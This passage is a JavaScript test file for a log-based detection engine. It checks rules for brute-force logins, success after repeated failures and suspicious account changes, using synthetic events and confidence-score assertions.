import test from 'node:test';
import assert from 'node:assert/strict';
import {
  makeContext, makeEvent, runRule, ingestText, ingestText as _ingest, countRows, addInvestigation,
} from './helpers.js';
import { priorityFrom } from '../src/util.js';
import {
  isAuthFailure, isAuthSuccess, isMachineAccount, isAdminAccount, isPrivilegedGroup, isServiceAccount,
  isExternalIp,
} from '../src/detection/helpers.js';
import { BUILTIN_RULES, RULE_MAP } from '../src/detection/rules/index.js';
import { runDetection, runInvestigationAnalysis, runAllInvestigations } from '../src/detection/engine.js';
import {
  updateDetectionStatusService, getDetectionDetail, updateRuleService, resetRuleService, listRulesService,
} from '../src/services.js';

const REF_NOW = Date.parse('2026-12-30T23:59:00.000Z');
const T0 = Date.parse('2026-12-28T02:00:00.000Z');
const at = (seconds) => new Date(T0 + seconds * 1000).toISOString();
/** Clone a synthetic event at a different offset (keeps timestamp and ts_ms consistent). */
const shiftEvent = (e, seconds) => ({ ...e, timestamp: at(seconds), ts_ms: T0 + seconds * 1000 });

function authFailure(partial = {}) {
  return makeEvent({
    action: 'ssh_login_failed', event_type: 'authentication', outcome: 'failure',
    username: 'svc-backup', source_ip: '203.0.113.45', hostname: 'web-01',
    ...partial,
  });
}

function authSuccess(partial = {}) {
  return makeEvent({
    action: 'ssh_login_success', event_type: 'authentication', outcome: 'success',
    username: 'svc-backup', source_ip: '203.0.113.45', hostname: 'web-01',
    ...partial,
  });
}

function sudoEvent(partial = {}) {
  return makeEvent({
    action: 'sudo_command', event_type: 'privilege', outcome: 'success',
    username: 'svc-backup', actor: 'svc-backup', target_user: 'root', hostname: 'web-01',
    ...partial,
  });
}

function serviceEvent(partial = {}) {
  return makeEvent({
    action: 'service_started', event_type: 'service', hostname: 'web-01', ...partial,
  });
}

function processEvent(partial = {}) {
  return makeEvent({
    action: 'windows_process_created', event_type: 'process', hostname: 'DC-01.lab.internal',
    process_name: 'C:\\Windows\\System32\\cmd.exe', username: 'svc_helpdesk', ...partial,
  });
}

function networkEvent(partial = {}) {
  return makeEvent({
    action: 'connection_allowed', event_type: 'network', outcome: 'success', hostname: 'web-01',
    source_ip: '10.20.1.10', destination_ip: '203.0.113.45', destination_port: 443,
    ...partial,
  });
}

function adminLogin(partial = {}) {
  return makeEvent({
    action: 'windows_logon_success', event_type: 'authentication', outcome: 'success',
    username: 'Administrator', source_ip: '203.0.113.45', logon_type: '10',
    hostname: 'DC-01.lab.internal', ...partial,
  });
}

// ---------------------------------------------------------------------------
// Rule catalogue and detection helpers
// ---------------------------------------------------------------------------

test('built-in rule catalogue exposes eight complete, uniquely identified rules', () => {
  assert.equal(BUILTIN_RULES.length, 8);
  assert.equal(RULE_MAP.size, 8);
  const expectedIds = [
    'auth-bruteforce', 'auth-success-after-failures', 'suspicious-account-activity', 'unusual-privilege-escalation',
    'unexpected-service-activity', 'suspicious-process-execution', 'suspicious-network-connections',
    'unusual-admin-activity',
  ];
  assert.deepEqual(BUILTIN_RULES.map((r) => r.id).sort(), [...expectedIds].sort());
  for (const rule of BUILTIN_RULES) {
    assert.ok(rule.name.length > 5);
    assert.ok(rule.description.length > 40);
    assert.match(rule.description, /can (also|be|indicate|trigger|result|reflect|overlap|match)|not proof|lead|verify|confirm|review|legitimate|simply|common/i, `${rule.id} must frame findings cautiously`);
    assert.ok(['medium', 'high', 'low'].includes(rule.severity));
    assert.ok(rule.confidence >= 50 && rule.confidence <= 85);
    assert.equal(typeof rule.run, 'function');
    assert.ok(Array.isArray(rule.configSchema) && rule.configSchema.length >= 2);
    assert.equal(typeof rule.defaultConfig, 'object');
    for (const field of rule.configSchema) {
      assert.ok(field.key && field.label && field.type);
      assert.ok(Object.prototype.hasOwnProperty.call(rule.defaultConfig, field.key), `${rule.id}.${field.key} must have a default`);
    }
  }
});

test('detection helpers classify failures, successes, machine/admin accounts and external addresses', () => {
  assert.equal(isAuthFailure(authFailure()), true);
  assert.equal(isAuthFailure(authFailure({ action: 'pam_auth_failure' })), false);
  assert.equal(isAuthFailure(authFailure({ action: 'ssh_invalid_user' })), false);
  assert.equal(isAuthFailure(authFailure({ action: 'sudo_auth_failure' })), false);
  assert.equal(isAuthFailure(authFailure({ action: 'windows_account_locked' })), false);
  assert.equal(isAuthFailure(authFailure({ fields: { support_only: true } })), false);
  assert.equal(isAuthFailure(authFailure({ outcome: 'success' })), false);
  assert.equal(isAuthFailure(authFailure({ event_type: 'account' })), false);
  assert.equal(isAuthFailure(null), false);

  assert.equal(isAuthSuccess(authSuccess()), true);
  for (const action of ['session_opened', 'ssh_session_opened', 'pam_session_opened', 'windows_logoff', 'ssh_disconnected', 'windows_explicit_credentials', 'windows_special_privileges', 'su_success', 'windows_kerberos_tgt', 'windows_kerberos_service_ticket']) {
    assert.equal(isAuthSuccess(authSuccess({ action })), false, `${action} is not a login success`);
  }
  assert.equal(isAuthSuccess(authSuccess({ fields: { support_only: true } })), false);
  assert.equal(isAuthSuccess(authSuccess({ outcome: 'failure' })), false);

  assert.equal(isMachineAccount('WIN-01$'), true);
  assert.equal(isMachineAccount('SYSTEM'), true);
  assert.equal(isMachineAccount('Local Service'), true);
  assert.equal(isMachineAccount('alice'), false);
  assert.equal(isMachineAccount(null), false);
  assert.equal(isMachineAccount('svc-backup'), false);

  assert.equal(isAdminAccount('root'), true);
  assert.equal(isAdminAccount('Administrator'), true);
  assert.equal(isAdminAccount('CORP\\Administrator'), true);
  assert.equal(isAdminAccount('alice'), false);
  assert.equal(isAdminAccount('ops-admin', { admin_accounts: ['ops-admin'] }), true);
  assert.equal(isAdminAccount('root', { admin_accounts: ['ops-admin'] }), false);

  assert.equal(isPrivilegedGroup('sudo'), true);
  assert.equal(isPrivilegedGroup('Administrators'), true);
  assert.equal(isPrivilegedGroup('CORP\\Domain Admins'), true);
  assert.equal(isPrivilegedGroup('developers'), false);
  assert.equal(isPrivilegedGroup('custom-group', { privileged_groups: ['custom-group'] }), true);

  assert.equal(isServiceAccount('www-data'), true);
  assert.equal(isServiceAccount('svc-backup'), true);
  assert.equal(isServiceAccount('svcmon'), false);
  assert.equal(isServiceAccount('alice'), false);

  assert.equal(isExternalIp('203.0.113.45'), true);
  assert.equal(isExternalIp('198.51.100.7'), true);
  assert.equal(isExternalIp('10.20.4.15'), false);
  assert.equal(isExternalIp('192.168.1.20'), false);
  assert.equal(isExternalIp('172.16.0.5'), false);
  assert.equal(isExternalIp('127.0.0.1'), false);
  assert.equal(isExternalIp('fe80::1'), false);
  assert.equal(isExternalIp(null), false);
});

// ---------------------------------------------------------------------------
// 1. Repeated failed authentication attempts
// ---------------------------------------------------------------------------

test('brute force rule flags clustered failures, scores external/admin sources higher, and ignores support-only lines', () => {
  const failures = [0, 30, 60, 90, 120].map((s) => authFailure({ timestamp: at(s) }));
  const findings = runRule('auth-bruteforce', failures);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.rule_id, 'auth-bruteforce');
  assert.equal(f.severity, 'medium');
  assert.equal(f.confidence, 78, '65 + 5 base + 8 external');
  assert.equal(f.title, "Repeated failed logins for 'svc-backup' from 203.0.113.45");
  assert.equal(f.events.length, 5);
  assert.equal(f.first_seen, at(0));
  assert.equal(f.last_seen, at(120));
  const prio = priorityFrom('medium', 78);
  assert.equal(f.priority_score, prio.score);
  assert.equal(f.priority_label, prio.label);
  assert.match(f.explanation, /5 failed authentication events/);
  assert.match(f.explanation, /does not by itself confirm an attack/);
  assert.match(f.explanation, /outside private\/loopback ranges/);
  assert.deepEqual(f.entities.usernames, ['svc-backup']);
  assert.deepEqual(f.entities.ips, ['203.0.113.45']);
  assert.deepEqual(f.entities.hosts, ['web-01']);

  // Private sources and different accounts shift confidence in sensible directions.
  const privateFailures = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), source_ip: '10.20.4.15' }));
  const priv = runRule('auth-bruteforce', privateFailures);
  assert.equal(priv.length, 1);
  assert.equal(priv[0].confidence, 70, '65 + 5 base, private IP adds nothing');
  assert.match(priv[0].explanation, /private, loopback, or link-local/);

  const adminFailures = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), username: 'Administrator' }));
  const adm = runRule('auth-bruteforce', adminFailures);
  assert.equal(adm[0].confidence, 82, '65 + 5 base + 8 external + 4 admin');

  const moreFailures = [0, 10, 20, 30, 40, 50, 60, 70, 80, 90, 100, 110, 120, 130, 140].map((s) => authFailure({ timestamp: at(s) }));
  const big = runRule('auth-bruteforce', moreFailures);
  assert.equal(big[0].confidence, 88, '65 + capped delta 15 + 8 external');
  assert.equal(big[0].events.length, 15);
});

test('brute force rule thresholds, windows, grouping, and support-only exclusions behave correctly', () => {
  // Four failures are below the default threshold.
  const four = [0, 10, 20, 30].map((s) => authFailure({ timestamp: at(s) }));
  assert.deepEqual(runRule('auth-bruteforce', four), []);

  // Configurable threshold and window.
  const three = [0, 15 * 60, 30 * 60].map((s) => authFailure({ timestamp: at(s) }));
  assert.deepEqual(runRule('auth-bruteforce', three), []);
  const tuned = runRule('auth-bruteforce', three, { threshold: 3, window_minutes: 20 });
  assert.equal(tuned.length, 1);
  assert.equal(tuned[0].events.length, 3);
  assert.match(tuned[0].explanation, /threshold 3 within 20 minutes/);

  // Gap boundary: exactly the window keeps the cluster together, one second more splits it.
  const edge = [0, 600, 1200, 1800, 2400].map((s) => authFailure({ timestamp: at(s) }));
  assert.equal(runRule('auth-bruteforce', edge).length, 1);
  const split = [0, 600, 1200, 1800, 2401].map((s) => authFailure({ timestamp: at(s) }));
  assert.deepEqual(runRule('auth-bruteforce', split), []);

  // Support-only failure lines never count toward the threshold...
  const supportOnly = [
    authFailure({ timestamp: at(0), action: 'pam_auth_failure', fields: { support_only: true } }),
    authFailure({ timestamp: at(1), action: 'ssh_invalid_user' }),
    authFailure({ timestamp: at(2), action: 'sudo_auth_failure' }),
    authFailure({ timestamp: at(3), action: 'windows_account_locked' }),
    authFailure({ timestamp: at(4), fields: { support_only: true } }),
    authFailure({ timestamp: at(5), username: 'svc-backup', action: 'custom_failed' }),
  ];
  assert.deepEqual(runRule('auth-bruteforce', supportOnly), []);
  // ...and are excluded from evidence for a real cluster.
  const mixed = [
    ...[0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s) })),
    authFailure({ timestamp: at(15), action: 'pam_auth_failure', fields: { support_only: true } }),
    authFailure({ timestamp: at(25), action: 'ssh_invalid_user' }),
    authFailure({ timestamp: at(35), action: 'windows_account_locked' }),
  ];
  const mixedFinding = runRule('auth-bruteforce', mixed);
  assert.equal(mixedFinding.length, 1);
  assert.equal(mixedFinding[0].events.length, 5);
  assert.ok(mixedFinding[0].events.every((e) => isAuthFailure(e)));

  // Machine accounts are ignored by default but can be enabled.
  const machine = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), username: 'WIN-01$' }));
  assert.deepEqual(runRule('auth-bruteforce', machine), []);
  const machineOn = runRule('auth-bruteforce', machine, { ignore_machine_accounts: false });
  assert.equal(machineOn.length, 1);
  assert.equal(machineOn[0].events.length, 5);
  const machineActor = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), actor: 'WIN-01$' }));
  assert.deepEqual(runRule('auth-bruteforce', machineActor), []);

  // A machine-account key normally lands in its own cluster (username + IP), not with a human account.
  const spoofed = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), username: 'svc-backup', actor: 'WIN-01$' }));
  assert.deepEqual(runRule('auth-bruteforce', spoofed), []);
  const spoofedOn = runRule('auth-bruteforce', spoofed, { ignore_machine_accounts: false });
  assert.equal(spoofedOn.length, 1);
  assert.equal(spoofedOn[0].confidence, 78);
});

test('brute force rule groups by account and source and handles missing identifiers', () => {
  // Same account, different source IPs -> two independent findings.
  const twoSources = [
    ...[0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), source_ip: '203.0.113.45' })),
    ...[50, 60, 70, 80, 90].map((s) => authFailure({ timestamp: at(s), source_ip: '198.51.100.9' })),
  ];
  const bySrc = runRule('auth-bruteforce', twoSources);
  assert.equal(bySrc.length, 2);
  assert.notEqual(bySrc[0].title, bySrc[1].title);

  // Same source IP, different accounts with fewer than threshold each -> no finding.
  const spreadUsers = [
    ...[0, 10, 20].map((s) => authFailure({ timestamp: at(s), username: 'alice' })),
    ...[30, 40, 50].map((s) => authFailure({ timestamp: at(s), username: 'bob' })),
  ];
  assert.deepEqual(runRule('auth-bruteforce', spreadUsers), []);
  // The same events with threshold 3 yield one finding per account.
  assert.equal(runRule('auth-bruteforce', spreadUsers, { threshold: 3 }).length, 2);

  // Source IP present but no username.
  const noUser = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), username: null }));
  const noUserFinding = runRule('auth-bruteforce', noUser);
  assert.equal(noUserFinding.length, 1);
  assert.match(noUserFinding[0].title, /an unknown account/);
  assert.equal(noUserFinding[0].confidence, 78);

  // Username present but no source IP: confidence is limited and the explanation says so.
  const noIp = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), source_ip: null }));
  const noIpFinding = runRule('auth-bruteforce', noIp);
  assert.equal(noIpFinding.length, 1);
  assert.equal(noIpFinding[0].confidence, 70, '65 + 5 base, no external bonus');
  assert.match(noIpFinding[0].explanation, /No source IP address was present/);
  assert.match(noIpFinding[0].title, /an unidentified source/);

  // Neither identifier -> unusable for this rule.
  const anonymous = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), username: null, source_ip: null }));
  assert.deepEqual(runRule('auth-bruteforce', anonymous), []);

  // Non-authentication failures and successes are ignored.
  const nonAuth = [0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), event_type: 'account' }));
  assert.deepEqual(runRule('auth-bruteforce', nonAuth), []);
  const successes = [0, 10, 20, 30, 40].map((s) => authSuccess({ timestamp: at(s) }));
  assert.deepEqual(runRule('auth-bruteforce', successes), []);
});

// ---------------------------------------------------------------------------
// 2. Successful authentication after repeated failures
// ---------------------------------------------------------------------------

test('success-after-failures rule correlates a successful login with preceding failures for the same account and source', () => {
  const events = [
    ...[0, 60, 120, 180, 240].map((s) => authFailure({ timestamp: at(s), action: 'windows_logon_failed' })),
    authSuccess({ timestamp: at(300), action: 'windows_logon_success', logon_type: '3' }),
  ];
  const findings = runRule('auth-success-after-failures', events);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'high');
  assert.equal(f.confidence, 89, '82 + 4 base + 3 external');
  assert.equal(f.title, "Successful login for 'svc-backup' after 5 failures from 203.0.113.45");
  assert.equal(f.events.length, 6);
  assert.equal(f.events[5].id, events[5].id, 'the successful login is the final evidence event');
  assert.equal(f.first_seen, at(0));
  assert.equal(f.last_seen, at(300));
  assert.match(f.explanation, /5 failed authentication events for 'svc-backup' were followed by a successful authentication/);
  assert.match(f.explanation, /inside the 15 minutes lookback window/);
  assert.match(f.explanation, /matched the successful login source when source addresses were present/);
  assert.match(f.explanation, /outside private\/loopback ranges/);
  assert.match(f.explanation, /investigation lead, not a confirmed compromise/);
  assert.match(f.explanation, /logon type 3/);
  const prio = priorityFrom('high', 89);
  assert.equal(f.priority_score, prio.score);
  assert.equal(f.priority_label, prio.label);

  // Admin + external + named logon type push the finding higher.
  const adminEvents = [
    ...[0, 30, 60, 90, 120].map((s) => authFailure({ timestamp: at(s), username: 'Administrator' })),
    authSuccess({
      timestamp: at(150), username: 'Administrator', logon_type: '10',
      fields: { logon_type_name: 'RemoteInteractive' },
    }),
  ];
  const adminFinding = runRule('auth-success-after-failures', adminEvents);
  assert.equal(adminFinding.length, 1);
  assert.equal(adminFinding[0].confidence, 94, '82 + 4 base + 5 admin + 3 external');
  assert.match(adminFinding[0].explanation, /logon type 10/);
  assert.match(adminFinding[0].explanation, /RemoteInteractive/);
  assert.match(adminFinding[0].explanation, /is treated as an administrative account/);

  // More failures add a small, capped confidence bonus.
  const many = [
    ...Array.from({ length: 8 }, (_, i) => authFailure({ timestamp: at(i * 10) })),
    authSuccess({ timestamp: at(100) }),
  ];
  assert.equal(runRule('auth-success-after-failures', many)[0].confidence, 90, '82 + 4 + floor(3/2)=1 + 3');
});

test('success-after-failures rule respects thresholds, lookback windows, and redirect-only successes', () => {
  const base = [0, 30, 60, 90].map((s) => authFailure({ timestamp: at(s) }));
  // Four failures are below the default threshold of five.
  assert.deepEqual(runRule('auth-success-after-failures', [...base, authSuccess({ timestamp: at(120) })]), []);
  // A lower configured threshold accepts them.
  const tuned = runRule('auth-success-after-failures', [...base, authSuccess({ timestamp: at(120) })], { failures_threshold: 4 });
  assert.equal(tuned.length, 1);
  assert.equal(tuned[0].events.length, 5);

  // Failures must fall inside the lookback window ending at the success.
  const fiveInWindow = [-900, -720, -540, -360, -180].map((s) => authFailure({ timestamp: at(s) }));
  const success = authSuccess({ timestamp: at(0) });
  assert.equal(runRule('auth-success-after-failures', [...fiveInWindow, success]).length, 1, 'failure exactly 15 minutes earlier is included');
  const firstTooOld = authFailure({ timestamp: at(-901) });
  assert.deepEqual(runRule('auth-success-after-failures', [firstTooOld, ...fiveInWindow.slice(1), success]), [], 'failure 15m01s earlier falls outside the window');
  const shorter = runRule('auth-success-after-failures', [firstTooOld, ...fiveInWindow.slice(1), success], { window_minutes: 16 });
  assert.equal(shorter.length, 1);

  // Failures after the success do not count; a success with no preceding failure does not trigger.
  const onlyLater = [
    ...[60, 90, 120, 150, 180].map((s) => authFailure({ timestamp: at(s) })),
    authSuccess({ timestamp: at(10) }),
  ];
  assert.equal(runRule('auth-success-after-failures', onlyLater).length, 0, 'four failures precede the success at t=10s (five do not)');
  assert.deepEqual(runRule('auth-success-after-failures', [authSuccess({ timestamp: at(0) })]), []);

  // Non-login successes (sessions, su, logoff) are not treated as the successful authentication.
  const nonLogin = [
    ...[0, 30, 60, 90, 120].map((s) => authFailure({ timestamp: at(s) })),
    authSuccess({ timestamp: at(150), action: 'session_opened' }),
    authSuccess({ timestamp: at(151), action: 'su_success' }),
    authSuccess({ timestamp: at(152), action: 'windows_logoff' }),
    authSuccess({ timestamp: at(153), fields: { support_only: true } }),
  ];
  assert.deepEqual(runRule('auth-success-after-failures', nonLogin), []);

  // Support-only failure lines do not count toward the threshold.
  const supportHeavy = [
    ...[0, 30, 60, 90].map((s) => authFailure({ timestamp: at(s) })),
    authFailure({ timestamp: at(100), action: 'pam_auth_failure', fields: { support_only: true } }),
    authFailure({ timestamp: at(110), action: 'ssh_invalid_user' }),
    authFailure({ timestamp: at(115), action: 'windows_account_locked' }),
    authSuccess({ timestamp: at(120) }),
  ];
  assert.deepEqual(runRule('auth-success-after-failures', supportHeavy), []);
});

test('success-after-failures rule handles source matching, machine accounts, and missing IPs', () => {
  const failures = (ip, n = 5) => Array.from({ length: n }, (_, i) => authFailure({ timestamp: at(i * 20), source_ip: ip }));
  // Different source for the success -> no finding when sources must match.
  assert.deepEqual(runRule('auth-success-after-failures', [...failures('203.0.113.45'), authSuccess({ timestamp: at(120), source_ip: '198.51.100.9' })]), []);
  const relaxed = runRule('auth-success-after-failures', [...failures('203.0.113.45'), authSuccess({ timestamp: at(120), source_ip: '198.51.100.9' })], { require_same_source: false });
  assert.equal(relaxed.length, 1);
  assert.match(relaxed[0].explanation, /were matched by account name only/);

  // Missing source on one side prevents a same-source match, but not account-only matching.
  assert.deepEqual(runRule('auth-success-after-failures', [...failures('203.0.113.45'), authSuccess({ timestamp: at(120), source_ip: null })]), []);
  const relaxedNoIp = runRule('auth-success-after-failures', [...failures('203.0.113.45'), authSuccess({ timestamp: at(120), source_ip: null })], { require_same_source: false });
  assert.equal(relaxedNoIp.length, 1);
  assert.match(relaxedNoIp[0].explanation, /No source IP was recorded/);
  assert.equal(relaxedNoIp[0].confidence, 86, '82 + 4, no external bonus');

  // Failures without an IP cannot match a success that has an IP in same-source mode.
  assert.deepEqual(runRule('auth-success-after-failures', [...failures(null), authSuccess({ timestamp: at(120) })]), []);
  assert.equal(runRule('auth-success-after-failures', [...failures(null), authSuccess({ timestamp: at(120) })], { require_same_source: false }).length, 1);

  // Mixed sources: failures from other addresses are excluded from the evidence, so only the
  // five failures from the success's own source count toward the threshold.
  const mixedSources = [
    authFailure({ timestamp: at(0), source_ip: '203.0.113.45' }),
    authFailure({ timestamp: at(10), source_ip: '203.0.113.45' }),
    authFailure({ timestamp: at(20), source_ip: '198.51.100.9' }),
    authFailure({ timestamp: at(30), source_ip: '198.51.100.9' }),
    authFailure({ timestamp: at(40), source_ip: '198.51.100.9' }),
    authFailure({ timestamp: at(50), source_ip: '198.51.100.9' }),
    authFailure({ timestamp: at(60), source_ip: '198.51.100.9' }),
    authSuccess({ timestamp: at(70), source_ip: '198.51.100.9' }),
  ];
  const mixed = runRule('auth-success-after-failures', mixedSources);
  assert.equal(mixed.length, 1);
  assert.equal(mixed[0].events.length, 6, '5 matching failures + success');
  assert.match(mixed[0].title, /after 5 failures/);
  assert.ok(mixed[0].events.every((e) => e.source_ip === '198.51.100.9'));
  // With only four failures from the success's source (plus unrelated failures elsewhere), nothing fires.
  const mixedBelow = mixedSources.filter((_, i) => i !== 2);
  assert.deepEqual(runRule('auth-success-after-failures', mixedBelow), []);

  // Machine accounts are skipped by default.
  const machine = [
    ...[0, 10, 20, 30, 40].map((s) => authFailure({ timestamp: at(s), username: 'WIN-01$' })),
    authSuccess({ timestamp: at(50), username: 'WIN-01$' }),
  ];
  assert.deepEqual(runRule('auth-success-after-failures', machine), []);
  const machineOn = runRule('auth-success-after-failures', machine, { ignore_machine_accounts: false });
  assert.equal(machineOn.length, 1);

  // Failures and success for different accounts never correlate.
  assert.deepEqual(runRule('auth-success-after-failures', [...failures('203.0.113.45'), authSuccess({ timestamp: at(120), username: 'alice' })]), []);
});

// ---------------------------------------------------------------------------
// 3. Suspicious account activity
// ---------------------------------------------------------------------------

test('suspicious account rule flags newly created UID 0 accounts and privileged group additions', () => {
  const created = makeEvent({
    timestamp: '2026-12-28T02:26:31Z', source_type: 'linux_auth', source: 'useradd', hostname: 'web-01',
    action: 'user_created', event_type: 'account', outcome: 'success', username: 'svcmon', actor: 'root',
    severity: 'high', fields: { uid: 0, shell: '/bin/bash' },
  });
  const passwd = makeEvent({
    timestamp: '2026-12-28T02:27:05Z', source_type: 'linux_auth', source: 'passwd', hostname: 'web-01',
    action: 'password_changed', event_type: 'account', outcome: 'success', username: 'svcmon',
  });
  const findings = runRule('suspicious-account-activity', [created, passwd]);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'critical');
  assert.equal(f.confidence, 89, '75 + 6 base + 8 uid 0');
  assert.equal(f.title, "New account 'svcmon' granted elevated privileges");
  assert.deepEqual(f.events.map((e) => e.id), [created.id, passwd.id]);
  assert.match(f.explanation, /UID 0/);
  assert.match(f.explanation, /shell \/bin\/bash/);
  assert.match(f.explanation, /a password was set or changed for the account/);
  assert.match(f.explanation, /consistent with persistence or backdoor establishment/);
  assert.match(f.explanation, /can also be legitimate onboarding/);
  assert.match(f.evidence_summary, /with UID 0/);
  assert.match(f.evidence_summary, /1 password change\(s\)/);
  assert.equal(f.priority_score, priorityFrom('critical', 89).score);
  assert.equal(f.priority_label, priorityFrom('critical', 89).label);

  // UID 0 alone (no password follow-up) is enough.
  const uidOnly = runRule('suspicious-account-activity', [created]);
  assert.equal(uidOnly.length, 1);
  assert.equal(uidOnly[0].confidence, 89, '75 + 6 + 8');
  assert.deepEqual(uidOnly[0].events.map((e) => e.id), [created.id]);

  // Created account added to a privileged group inside the window.
  const bob = makeEvent({
    timestamp: at(0), action: 'user_created', event_type: 'account', outcome: 'success', username: 'bob', actor: 'root', hostname: 'web-01',
    fields: { uid: 1002, shell: '/bin/bash' },
  });
  const sudoAdd = makeEvent({
    timestamp: at(60), action: 'group_member_added', event_type: 'privilege', outcome: 'success', username: 'bob', target_user: 'sudo', actor: 'root', hostname: 'web-01',
  });
  const viaGroup = runRule('suspicious-account-activity', [bob, sudoAdd]);
  assert.equal(viaGroup.length, 1);
  assert.equal(viaGroup[0].severity, 'critical');
  assert.equal(viaGroup[0].confidence, 85, '75 + 6 + 4 privileged group');
  assert.equal(viaGroup[0].title, "New account 'bob' granted elevated privileges");
  assert.match(viaGroup[0].explanation, /added to privileged group\(s\): sudo/);
  assert.deepEqual(viaGroup[0].events.map((e) => e.id), [bob.id, sudoAdd.id]);

  // Windows variants: account created then added to Administrators; group resolved from target_user.
  const winCreate = makeEvent({
    timestamp: at(0), source_type: 'windows_event', action: 'windows_account_created', event_type: 'account', outcome: 'success',
    username: 'svc_helpdesk', actor: 'Administrator', hostname: 'DC-01.lab.internal',
  });
  const winGroup = makeEvent({
    timestamp: at(30), source_type: 'windows_event', action: 'windows_group_member_added', event_type: 'privilege', outcome: 'success',
    username: 'svc_helpdesk', target_user: 'Administrators', actor: 'Administrator', hostname: 'DC-01.lab.internal',
    fields: { group_name: 'Administrators' },
  });
  const win = runRule('suspicious-account-activity', [winCreate, winGroup]);
  assert.equal(win.length, 1);
  assert.match(win[0].explanation, /Administrators/);
  // The group addition happened 30 minutes after creation: still inside the default 30 minute window.
  const lateGroup = shiftEvent(winGroup, 30 * 60 - 1);
  assert.equal(runRule('suspicious-account-activity', [winCreate, lateGroup]).length, 1);
  // One second past the window it no longer counts.
  const tooLateGroup = shiftEvent(winGroup, 30 * 60 + 1);
  assert.equal(runRule('suspicious-account-activity', [winCreate, tooLateGroup]).length, 0);

  // Non-privileged group additions and unrelated accounts do not elevate the finding.
  const devAdd = { ...sudoAdd, id: 999001, target_user: 'developers' };
  assert.deepEqual(runRule('suspicious-account-activity', [bob, devAdd]), []);
});

test('suspicious account rule flags external use of new accounts, create-delete pairs, and audit clearing', () => {
  const created = makeEvent({
    timestamp: at(0), action: 'user_created', event_type: 'account', outcome: 'success', username: 'dave', actor: 'ops', hostname: 'web-01',
    fields: { uid: 1005, shell: '/bin/bash' },
  });
  const externalLogin = authSuccess({ timestamp: at(600), username: 'dave', source_ip: '203.0.113.9', action: 'ssh_login_success' });
  const viaExternal = runRule('suspicious-account-activity', [created, externalLogin]);
  assert.equal(viaExternal.length, 1);
  assert.equal(viaExternal[0].severity, 'high', 'not elevated: keeps rule severity');
  assert.equal(viaExternal[0].confidence, 84, '75 + 6 + 3 external follow-up');
  assert.equal(viaExternal[0].title, "New account 'dave' used from an external address");
  assert.match(viaExternal[0].explanation, /external address\(es\) 203\.0\.113\.9/);
  assert.deepEqual(viaExternal[0].events.map((e) => e.id), [created.id, externalLogin.id]);

  // Internal login does not trigger, and the window boundary is honoured.
  const internalLogin = { ...externalLogin, id: 999101, source_ip: '10.20.4.15' };
  assert.deepEqual(runRule('suspicious-account-activity', [created, internalLogin]), []);
  const lateLogin = shiftEvent(externalLogin, 30 * 60 + 1);
  assert.deepEqual(runRule('suspicious-account-activity', [created, lateLogin]), []);
  const boundaryLogin = shiftEvent(externalLogin, 30 * 60);
  assert.equal(runRule('suspicious-account-activity', [created, boundaryLogin]).length, 1);
  // A login before creation is not a follow-up.
  const earlyLogin = shiftEvent(externalLogin, -30);
  assert.deepEqual(runRule('suspicious-account-activity', [created, earlyLogin]), []);

  // Custom severity flows through to the non-elevated finding.
  const critCfg = runRule('suspicious-account-activity', [created, externalLogin], { severity: 'critical' });
  assert.equal(critCfg[0].severity, 'critical');

  // Account created and deleted within the window: capped at medium severity and reduced confidence.
  const deleted = makeEvent({
    timestamp: at(600), action: 'user_deleted', event_type: 'account', outcome: 'success', username: 'dave', actor: 'ops', hostname: 'web-01',
  });
  const ephemeral = runRule('suspicious-account-activity', [created, deleted]);
  assert.equal(ephemeral.length, 1);
  assert.equal(ephemeral[0].title, "Account 'dave' created and deleted within 30 minutes");
  assert.equal(ephemeral[0].severity, 'medium');
  assert.equal(ephemeral[0].confidence, 65, '75 - 10');
  assert.deepEqual(ephemeral[0].events.map((e) => e.id), [created.id, deleted.id]);
  // Deletion outside the window is not linked.
  const lateDelete = shiftEvent(deleted, 31 * 60);
  assert.deepEqual(runRule('suspicious-account-activity', [created, lateDelete]), []);

  // Benign provisioning: plain creation with no risky follow-up produces no finding.
  assert.deepEqual(runRule('suspicious-account-activity', [created]), []);
  const benignBurstSize = [created, { ...created, id: 999301, username: 'erin' }];
  assert.deepEqual(runRule('suspicious-account-activity', benignBurstSize), [], 'two events stay below the burst threshold');

  // Audit log cleared: single-event finding, severity raised to critical, flag can be disabled.
  const cleared = makeEvent({
    timestamp: at(0), source_type: 'windows_event', action: 'windows_audit_log_cleared', event_type: 'audit', outcome: 'success',
    severity: 'critical', username: 'Administrator', actor: 'Administrator', hostname: 'DC-01.lab.internal', event_id: '1102',
    message: 'The audit log was cleared.',
  });
  const audit = runRule('suspicious-account-activity', [cleared]);
  assert.equal(audit.length, 1);
  assert.equal(audit[0].title, 'Audit log cleared on DC-01.lab.internal');
  assert.equal(audit[0].severity, 'critical');
  assert.equal(audit[0].confidence, 85, '75 + 10');
  assert.match(audit[0].explanation, /event ID 1102/);
  assert.match(audit[0].explanation, /T1070\.001/);
  assert.deepEqual(audit[0].events.map((e) => e.id), [cleared.id]);
  assert.deepEqual(runRule('suspicious-account-activity', [cleared], { flag_audit_clear: false }), []);
  const genericClear = { ...cleared, id: 999401, action: 'audit_log_cleared', severity: 'medium', event_id: null };
  const genericFinding = runRule('suspicious-account-activity', [genericClear]);
  assert.equal(genericFinding.length, 1);
  assert.equal(genericFinding[0].severity, 'high', 'max(config severity high, event severity medium)');
  const policyClear = { ...cleared, id: 999402, action: 'audit_policy_cleared', severity: 'medium' };
  assert.equal(runRule('suspicious-account-activity', [policyClear]).length, 1, 'audit-typed clear actions are recognised generically');
});

test('suspicious account rule detects bursts of lifecycle changes per actor and falls back to host', () => {
  const lifecycle = (s, username, action, actor = 'admin1', hostname = 'web-01') => makeEvent({
